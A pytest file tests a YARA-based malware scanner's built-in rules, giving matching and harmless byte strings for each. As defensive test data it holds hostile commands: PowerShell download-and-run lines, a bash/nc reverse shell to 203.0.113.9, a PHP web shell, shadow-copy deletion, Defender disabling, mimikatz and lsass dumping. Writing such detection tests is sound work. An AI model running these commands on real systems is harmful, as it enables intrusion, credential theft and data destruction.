import pytest

from tracestatics import samples
from tracestatics.findings import FindingCollector, Severity
from tracestatics.yara_rules import RuleError, RuleScanner, load_rules

MZ = b"MZ" + bytes(200)

# Each built-in rule: text that must match, and similar harmless text that must not.
CASES = {
    "scripts.powershell_download_and_run": (
        [
            b"IEX (New-Object Net.WebClient).DownloadString('http://a.example/x')",
            b"iwr https://a.example/i.ps1 | iex",
            b"Invoke-WebRequest http://a.example/a.exe -OutFile a.exe; Start-Process a.exe",
        ],
        [
            b"Invoke-WebRequest https://a.example/data.json -OutFile data.json",
            b"iex",
            b"iex ihy ii irm ise iwmi iwr kill",
        ],
    ),
    "scripts.powershell_encoded_command": (
        [
            b"powershell.exe -nop -enc " + b"QUJD" * 15,
            b"PowerShell -EncodedCommand " + b"QUJD" * 15,
        ],
        [b"powershell -ExecutionPolicy Bypass -File build.ps1", b"powershell -enc short"],
    ),
    "scripts.powershell_hidden_window": (
        [b"powershell -w hidden -c x", b"powershell.exe -NoP -WindowStyle Hidden x"],
        [b"powershell -WindowStyle Normal", b"the hidden window of powershell"],
    ),
    "scripts.windows_tool_misuse": (
        [
            b"certutil -urlcache -split -f http://a.example/a a.exe",
            b"mshta http://a.example/a.hta",
            b"regsvr32 /s /n /u /i:http://a.example/a.sct scrobj.dll",
            b"bitsadmin /transfer job http://a.example/a C:\\a",
        ],
        [b"certutil -hashfile a.exe SHA256", b"regsvr32 /s control.ocx", b"see mshta.exe docs"],
    ),
    "scripts.script_downloads_and_runs": (
        [
            b'CreateObject("MSXML2.XMLHTTP") CreateObject("ADODB.Stream")'
            b' CreateObject("WScript.Shell")'
        ],
        [b'CreateObject("MSXML2.XMLHTTP") only fetches data'],
    ),
    "scripts.script_starts_programs": (
        [b'Set s = CreateObject("WScript.Shell")\ns.Run "calc.exe"'],
        [b'Set s = CreateObject("WScript.Shell")\ns.Popup "hello"', b"thread.run()"],
    ),
    "scripts.script_hides_its_code": (
        [
            b"eval(atob('YWxlcnQoMSk='))",
            b"String.fromCharCode(" + b"72," * 25 + b"72)",
            b"x = " + b"Chr(72) & " * 12 + b"Chr(72)",
        ],
        [b"String.fromCharCode(72, 105)", b"atob(data)", b"Chr(13) & Chr(10)"],
    ),
    "scripts.python_runs_hidden_code": (
        [b"exec(base64.b64decode('eA=='))", b"exec(marshal.loads(x))"],
        [b"base64.b64decode(icon)", b"exec(open('setup.py').read())"],
    ),
    "scripts.web_shell": (
        [b"<?php @eval($_POST['c']); ?>", b"system( $_GET['x'] )"],
        [b"<?php echo $_GET['page'];", b"system('ls')"],
    ),
    "scripts.asks_for_password": (
        [b'display dialog "Password:" default answer "" with hidden answer'],
        [b'display dialog "Finished" buttons {"OK"}'],
    ),
    "scripts.password_sent_to_bare_address": (
        [b'<form action="http://203.0.113.9/a"><input type="password"></form>'],
        [
            b'<form action="/login"><input type="password"></form>',
            b'<form action="http://203.0.113.9/search"><input type="text"></form>',
        ],
    ),
    "behaviour.deletes_backups": (
        [b"vssadmin.exe Delete Shadows /All /Quiet", b"wmic shadowcopy delete"],
        [b"vssadmin list shadows", b"bcdedit /set testsigning on"],
    ),
    "behaviour.disables_protection": (
        [
            b"Set-MpPreference -DisableRealtimeMonitoring $true",
            b"Add-MpPreference -ExclusionPath C:\\x",
        ],
        [b"Set-MpPreference -DisableRealtimeMonitoring $false", b"Get-MpPreference"],
    ),
    "behaviour.ransom_note": (
        [b"All your important files have been encrypted! Pay 1 Bitcoin."],
        [
            b"Your files have been encrypted at rest by our service.",
            b"Bitcoin price today",
            b"Some of your private key files are encrypted." + bytes(20_000) + b"decryption key",
        ],
    ),
    "behaviour.steals_passwords": (
        [
            b"privilege::debug sekurlsa::logonpasswords",
            b"MiniDumpWriteDump of lsass.exe",
            b"rundll32 comsvcs.dll, MiniDump 612 a.dmp full",
        ],
        [b"MiniDumpWriteDump", b"lsass.exe"],
    ),
    "behaviour.starts_with_windows": (
        [b"HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", b"schtasks /create /tn x"],
        [b"Software\\Microsoft\\Windows\\CurrentVersion\\Uninstall"],
    ),
    "behaviour.restarts_from_user_folder": (
        [
            rb"reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /d %APPDATA%\a.exe",
            rb"schtasks /create /sc minute /tr C:\Users\x\AppData\Local\a.exe",
        ],
        [
            rb"CurrentVersion\Run /d C:\Program Files\Tool\a.exe",
            rb"schtasks /create /tr C:\backup.cmd",
            rb"CurrentVersion\Run" + b"\n%TEMP%",
        ],
    ),
    "behaviour.remote_control_shell": (
        [
            b"bash -i >& /dev/tcp/203.0.113.9/80 0>&1",
            b"exec 5<>/dev/tcp/203.0.113.9/80",
            b"nc 203.0.113.9 80 -e /bin/sh",
        ],
        [b"nc -z example.com 80", b"echo > /dev/tcp/localhost/80", b"bash -i"],
    ),
    "behaviour.sends_data_to_chat_service": (
        [b"https://api.telegram.org/bot12:ab/sendDocument", b"discord.com/api/webhooks/1/a"],
        [b"https://telegram.org/apps", b"https://discord.com/invite/a"],
    ),
    "behaviour.mines_cryptocurrency": (
        [b"stratum+tcp://pool.example.com:3333", b"xmrig.exe"],
        [b"stratum of rock", b"donate", b"QmFzZTY0xMRIgdGV4dA=="],
    ),
    "documents.pdf_reader_exploit": (
        [
            b"Collab.collectEmailInfo({msg: x});",
            b'util.printf("%45000f", 1)',
            b"media.newPlayer(null)",
        ],
        [b"util.printf('%.2f', total)", b"collab tools", b"app.media.players"],
    ),
    "documents.pdf_opens_attachment": (
        [b'this.exportDataObject({ cName: "a.doc", nLaunch: 2 });'],
        [b'this.exportDataObject({ cName: "a.doc" });', b"nLaunch: 0"],
    ),
    "documents.script_carries_machine_code": (
        [b"unescape('" + b"%u9090" * 25 + b"')", b'"' + b"\\x90" * 70 + b'"'],
        [b"%u00e9%u00e8", b'"\\x41\\x42"'],
    ),
    "programs.process_injection": (
        [MZ + b"VirtualAllocEx WriteProcessMemory CreateRemoteThread"],
        [
            b"VirtualAllocEx WriteProcessMemory CreateRemoteThread",
            MZ + b"VirtualAlloc WriteProcessMemory",
        ],
    ),
    "programs.upx_packed": ([MZ + b"UPX0" + bytes(36) + b"UPX1"], [b"UPX0 UPX1", MZ + b"UPX0"]),
    "programs.process_hollowing": (
        [
            MZ + b"NtUnmapViewOfSection WriteProcessMemory SetThreadContext ResumeThread",
            MZ
            + "ZwUnmapViewOfSection WriteProcessMemory SetThreadContext ResumeThread".encode(
                "utf-16-le"
            ),
        ],
        [
            b"NtUnmapViewOfSection WriteProcessMemory SetThreadContext ResumeThread",
            MZ + b"WriteProcessMemory SetThreadContext ResumeThread",  # A debugger does this.
        ],
    ),
    "programs.downloads_and_starts_files": (
        [MZ + b"URLDownloadToFileW CreateProcessW", MZ + b"URLDownloadToCacheFileA WinExec"],
        [
            MZ + b"URLDownloadToFileW",
            MZ + b"CreateProcessW InternetOpenW",
            b"URLDownloadToFile WinExec",
        ],
    ),
    "programs.reads_saved_passwords": (
        [MZ + rb"\Chrome\User Data\Default\Login Data CryptUnprotectData"],
        [MZ + b"CryptUnprotectData", MZ + rb"\User Data\Default\Login Data"],
    ),
    "programs.looks_for_analysis_tools": (
        [MZ + b"SbieDll.dll vboxservice.exe VMTOOLSD.exe"],
        [MZ + b"SbieDll.dll", MZ + b"vmtoolsd.exe qemu-ga", b"SbieDll.dll VBoxService vmtoolsd"],
    ),
    "programs.records_keyboard": (
        [MZ + b"SetWindowsHookExW GetAsyncKeyState InternetOpenW"],
        [
            MZ + b"SetWindowsHookExW InternetOpenW",
            MZ + b"SetWindowsHookExW GetAsyncKeyState",
            MZ + b"SetWindowsHookExW GetAsyncKeyState InternetOpenW" + bytes(2 * 1024 * 1024),
        ],
    ),
    "programs.eicar_test_file": ([samples.EICAR], [b"EICAR test file"]),
}


@pytest.fixture(scope="module")
def built_in():
    return load_rules()


def codes(rule_set, data: bytes) -> list[str]:
    findings = FindingCollector()
    RuleScanner(rule_set, findings).scan(data, None)
    return [item.code.removeprefix("yara.builtin.") for item in findings.results()]


def test_every_built_in_rule_has_test_cases_and_a_reason(built_in):
    names = set()
    for rule in built_in.rules:
        names.add(f"{rule.namespace.removeprefix('builtin.')}.{rule.identifier}")
        meta = dict(rule.metadata)
        assert Severity(meta["severity"])
        assert meta["title"]
        assert meta["why"].endswith(".")
    assert names == set(CASES)


@pytest.mark.parametrize("name", CASES)
def test_rule_matches_what_it_should(built_in, name):
    suspicious, harmless = CASES[name]
    for data in suspicious:
        assert name in codes(built_in, data), data
    for data in harmless:
        assert name not in codes(built_in, data), data


@pytest.mark.parametrize(
    "name", [n for n in CASES if not n.startswith(("programs.", "documents."))]
)
def test_rule_also_matches_wide_text(built_in, name):
    assert name in codes(built_in, CASES[name][0][0].decode().encode("utf-16-le"))


def test_match_is_reported_with_its_text_and_position(built_in):
    findings = FindingCollector()
    RuleScanner(built_in, findings).scan(b"@echo off\nvssadmin delete shadows /all", "run.bat")
    (evidence,) = findings.results()[0].evidence
    assert evidence.detail == "$vssadmin: vssadmin delete shadows"
    assert (evidence.offset, evidence.part) == (10, "run.bat")


def test_added_rules_are_used_and_change_the_fingerprint(built_in, tmp_path):
    (tmp_path / "mine.yar").write_text('rule mine { strings: $a = "needle" condition: $a }')
    (tmp_path / "notes.txt").write_text("not a rule")
    rule_set = load_rules(tmp_path)
    assert rule_set.count == built_in.count + 1
    assert rule_set.sha256 != built_in.sha256
    findings = FindingCollector()
    RuleScanner(rule_set, findings).scan(b"a needle here", None)
    (found,) = findings.results()
    assert (found.code, found.title, found.severity) == ("yara.added.mine.mine", "mine", "medium")


def test_broken_added_rule_is_named_in_the_error(tmp_path):
    (tmp_path / "broken.yar").write_text("rule broken { condition: nope }")
    with pytest.raises(RuleError, match="broken.yar"):
        load_rules(tmp_path)


def test_added_rules_cannot_pull_in_other_files(tmp_path):
    (tmp_path / "other.txt").write_text("rule b { condition: true }")
    (tmp_path / "a.yar").write_text(f'include "{(tmp_path / "other.txt").as_posix()}"')
    with pytest.raises(RuleError, match="include"):
        load_rules(tmp_path)
